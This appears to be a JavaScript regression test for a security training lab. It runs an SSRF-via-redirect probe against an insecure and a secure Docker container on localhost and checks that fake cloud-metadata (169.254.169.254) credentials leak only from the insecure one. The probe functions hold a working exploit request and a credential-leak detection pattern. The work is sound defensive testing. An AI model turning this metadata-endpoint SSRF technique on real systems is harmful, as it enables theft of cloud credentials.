// M3 regression gate: one-command differential proof for lab03.
//
// Brings up the insecure victim and the secure defense in turn (both publish on
// 127.0.0.1:5003 and share container_name "victim", so they CANNOT run at the
// same time — the matrix is sequential with a full `down -v` between targets).
// Runs the CP6 SSRF-via-redirect-loop probe against each and asserts the fake
// IMDS credential leaks on the victim but NOT on the defense — the "before /
// after patched" contrast the lab exists to demonstrate.
//
// Anti-false-pass: before judging a "no leak" as a pass, /health MUST confirm
// the target is actually up AND running the expected LAB_MODE. A container that
// never came up, or came up in the wrong mode, fails the gate instead of being
// silently read as "secure blocked the leak". Probe transport errors also fail.

import { execFile } from 'node:child_process';
import { mkdir, writeFile } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';
import { dirname, join, resolve } from 'node:path';
import { promisify } from 'node:util';

const execFileAsync = promisify(execFile);
const labRoot = resolve(dirname(fileURLToPath(import.meta.url)), '..');

// Both targets bind the same host port — run them one at a time.
const BASE_URL = 'http://127.0.0.1:5003';

// The redirect helper is reachable only inside the docker network; the victim
// resolves this name server-side. The test client never contacts it directly.
const REDIR = 'http://redirect-server:5000';

// target → compose file, expected LAB_MODE at /health, expected leak outcome, and
// whether the probe MUST carry a positive "defense blocked it" signal. The secure
// target requires expectBlocked so a broken secure bring-up (infra never came up)
// cannot masquerade as "defense worked" via mere token absence. `env` is passed to
// `compose up` so an inherited LAB_MODE can't flip the insecure target.
const matrix = [
    { target: 'insecure', compose: 'docker-compose.yml', expectMode: 'insecure', expectLeak: true, expectBlocked: false, env: { LAB_MODE: 'insecure' } },
    { target: 'secure', compose: 'docker-compose.secure.yml', expectMode: 'secure', expectLeak: false, expectBlocked: true, env: { LAB_MODE: 'secure' } }
];

// URL-safe base64 without padding — the encoding the redirect-server decodes.
function b64url(value) {
    return Buffer.from(value, 'utf8').toString('base64url');
}

// Spawn without throwing on non-zero exit so we can inspect output/stderr.
function run(command, args, env = {}) {
    return execFileAsync(command, args, { cwd: labRoot, env: { ...process.env, ...env } }).then(
        ({ stdout, stderr }) => ({ code: 0, stdout, stderr }),
        (error) => ({ code: error.code ?? 1, stdout: error.stdout ?? '', stderr: error.stderr ?? '' })
    );
}

async function composeDown(compose) {
    await run('docker', ['compose', '-f', compose, 'down', '-v', '--remove-orphans']);
}

// Returns the build/up result so the caller can surface stderr if the subsequent
// health wait times out (a failed pull/build otherwise hides behind that timeout).
function composeUp(compose, env = {}) {
    return run('docker', ['compose', '-f', compose, 'up', '-d', '--build', '--force-recreate'], env);
}

// Poll /health until it responds AND reports the expected mode. Returns the
// parsed health body; throws if the target never becomes healthy in the mode we
// asked for (so a down/wrong-mode container can never false-pass a "no leak").
async function waitForMode(expectMode, retries = 120) {
    let lastError = 'no response';
    for (let attempt = 0; attempt < retries; attempt += 1) {
        try {
            const response = await fetch(`${BASE_URL}/health`);
            if (response.ok) {
                const body = await response.json();
                if (body.mode === expectMode) return body;
                lastError = `health reports mode="${body.mode}", expected "${expectMode}"`;
            }
        } catch (error) {
            lastError = error.message;
        }
        await new Promise((wake) => setTimeout(wake, 1000));
    }
    throw new Error(`target never became healthy in mode="${expectMode}" (${lastError})`);
}

// CP6 exploit probe: drive a redirect loop through the diagnostic state (stopAt=7)
// toward the fake IMDS credential endpoint and read the victim's response body.
// Returns { leak, evidence } — leak=true when the response carries fake IMDS
// credential material. A transport error is surfaced (not swallowed as no-leak).
async function probeLeak() {
    const role = 'FLAG{imds_role_discovery_via_redirect_state}';
    const credsTarget = b64url(`http://169.254.169.254/latest/meta-data/iam/security-credentials/${role}`);
    const returnUrl = `${REDIR}/redir?to=${credsTarget}&stopAt=7`;

    const url = `${BASE_URL}/auth/callback?return_url=${encodeURIComponent(returnUrl)}`;
    const response = await fetch(url, { redirect: 'manual' });
    const body = await response.text();

    // Stable tokens (mirror tests/test_secure.sh assert_no_leak), not prose.
    const leakPattern = /FLAG\{|AccessKeyId|SecretAccessKey|FakeSessionToken|169\.254\.169\.254/;
    const leak = leakPattern.test(body);

    // Report the strongest signal first so the audit trail proves a real
    // credential dump (CP6), not merely an internal-IP echo.
    const evidenceTokens = [/FLAG\{imds_secret_access_key_leaked\}/, /AccessKeyId/, /SecretAccessKey/, /FLAG\{/, /169\.254\.169\.254/];
    const evidence = (evidenceTokens.map((t) => (body.match(t) || [])[0]).find(Boolean)) || 'none';
    return { leak, evidence, status: response.status };
}

// Secure-target liveness+refusal proof. A single-hop redirect straight at the
// IMDS metadata endpoint: the secure defense refuses it at the per-hop check
// with 403 "blocked redirect target". This distinguishes "defense actively
// blocked" from "the exploit infra never came up" — if redirect-server were
// down the victim's fetch would fail (5xx), not return the block signal. So a
// green secure target is not merely token-absence on the credential probe.
async function probeBlock() {
    const imds = b64url('http://169.254.169.254/latest/meta-data/iam/security-credentials/');
    const returnUrl = `${REDIR}/redir?to=${imds}&stopAt=1`;
    const url = `${BASE_URL}/auth/callback?return_url=${encodeURIComponent(returnUrl)}`;
    const response = await fetch(url, { redirect: 'manual' });
    const body = await response.text();
    const blocked = response.status === 403 || /blocked host|blocked redirect target/i.test(body);
    return { blocked, status: response.status };
}

async function runTarget({ target, compose, expectMode, expectLeak, expectBlocked, env }) {
    await composeDown(compose);
    const up = await composeUp(compose, env);
    try {
        await waitForMode(expectMode); // throws → gate fails loudly, no false-pass
    } catch (error) {
        if (up.stderr.trim()) console.error(`[${target}] compose up stderr:\n${up.stderr.trim()}`);
        throw error;
    }

    const probe = await probeLeak();
    // Only the secure target must additionally prove an active refusal (which
    // also proves the exploit infra actually came up for this bring-up).
    const block = expectBlocked ? await probeBlock() : { blocked: null, status: null };
    await composeDown(compose);

    // Leak matches expectation AND, when a block is required (secure target),
    // the defense produced a positive refusal signal on the single-hop probe.
    const pass = probe.leak === expectLeak && (!expectBlocked || block.blocked === true);
    return {
        target,
        expectLeak,
        observedLeak: probe.leak,
        evidence: probe.evidence,
        status: probe.status,
        expectBlocked: Boolean(expectBlocked),
        observedBlocked: block.blocked,
        blockStatus: block.status,
        pass
    };
}

const results = [];
for (const entry of matrix) {
    console.log(`\n=== ${entry.target} (${entry.compose}) — expect leak=${entry.expectLeak} ===`);
    try {
        const result = await runTarget(entry);
        console.log(`    mode=${entry.expectMode} status=${result.status} observedLeak=${result.observedLeak} evidence=${result.evidence} blocked=${result.observedBlocked} → ${result.pass ? 'PASS' : 'FAIL'}`);
        results.push(result);
    } catch (error) {
        console.error(`    ${entry.target} FAILED to evaluate: ${error.message}`);
        await composeDown(entry.compose);
        results.push({ target: entry.target, expectLeak: entry.expectLeak, observedLeak: null, evidence: error.message, pass: false });
    }
}

const summary = {
    timestamp: new Date().toISOString(),
    matrix: results,
    pass: results.every((result) => result.pass)
};

const outputDir = join(labRoot, 'evidence/regression');
await mkdir(outputDir, { recursive: true });
await writeFile(join(outputDir, 'summary.json'), `${JSON.stringify(summary, null, 2)}\n`);

console.log(`\n${JSON.stringify(summary, null, 2)}`);

if (!summary.pass) {
    console.error('\nregress FAIL: differential expectations not met; see evidence/regression/summary.json');
    process.exit(1);
}

console.log('\nregress PASS: insecure victim leaks the fake IMDS credential AND secure defense blocks it — confirmed.');
